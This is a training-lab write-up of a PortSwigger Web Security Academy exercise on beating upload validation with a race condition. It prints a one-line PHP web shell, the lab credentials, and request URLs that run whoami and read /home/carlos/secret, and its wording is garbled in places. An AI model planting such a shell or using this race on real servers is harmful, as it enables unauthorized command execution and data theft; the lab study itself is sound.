---
title: "Web Shell via Race Condition | PortSwigger"
description: >-
  Web Shell via Race Condition notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: file-arrow-up
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Web Shell via Race Condition

### Web Shell Upload via Race Condition

{% embed URL="https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-race-condition" %}

**Lab objective**

This lab features a d的upload image feature with apparently robust validation. /
However, it is possible to bypass this validation by using a **run condition** during processing of the file.

The goal is to upload a web shell PHP, then use it to read the sensitive file:/
`/home/carlos/secret`.

**Context**

* Authentication possible with: `wiener:peter`
* Only **JPG** and **PNG** files are allowed
* Server response takes about **1 to 2 seconds**, suggesting exploitable asynchronous processing

**Initial attempt**

Try to upload a classic PHP file:

```php
?php
system($_GET['cmd']);
?>
```

Outcome:

* Server refusal
* Message indicating that only JPG and PNG files are accepted

{% hint style="danger" %}
Sorry, only JPG & PNG files are allowed Sorry, there was an error uploading your file.
{% endhint %}

**Key observation**

A **perceptible time period** exists between:

1. When the file is written on the disk
2. When validation is complete and file potentially deleted

This time period opens the door to a race condition.

<figure><img src="../../.gitbook/assets/{BCD59826-AE27-4A5D-9DA9-58B8B364B135}.png" alt=""><figcaption></figcaption></figure>

**Operation of the race condition**

Launch an attack with **Intruder** (or an equivalent tool)

* Repetitive and fast delivery of the download request
* Payload null or repetitive, loop run

<figure><img src="../../.gitbook/assets/{4B4B4B94-EF40-47BB-8775-257EFA76076D}.png" alt=""><figcaption></figcaption></figure>

While the server processes uploads:

* Continuously refresh the URL of the assumed file

```bash
/files/avatars/cmd.php?cmd=whoami
```

At some point, the file is accessible **before** validation invalidates

* PHP code is then interpreted by the server

<figure><img src="../../.gitbook/assets/{3062563A-C86B-48E3-8D98-A81862460BB1}.png" alt=""><figcaption></figcaption></figure>

**Web Shell Exploitation**

Once executed, you can read the secret file:

```bash
/files/avatars/cmd.php?cmd=cat /home/carlos/secret
```

<figure><img src="../../.gitbook/assets/{D67F309F-B210-4E8D-9911-620183C6F16A}.png" alt=""><figcaption></figcaption></figure>
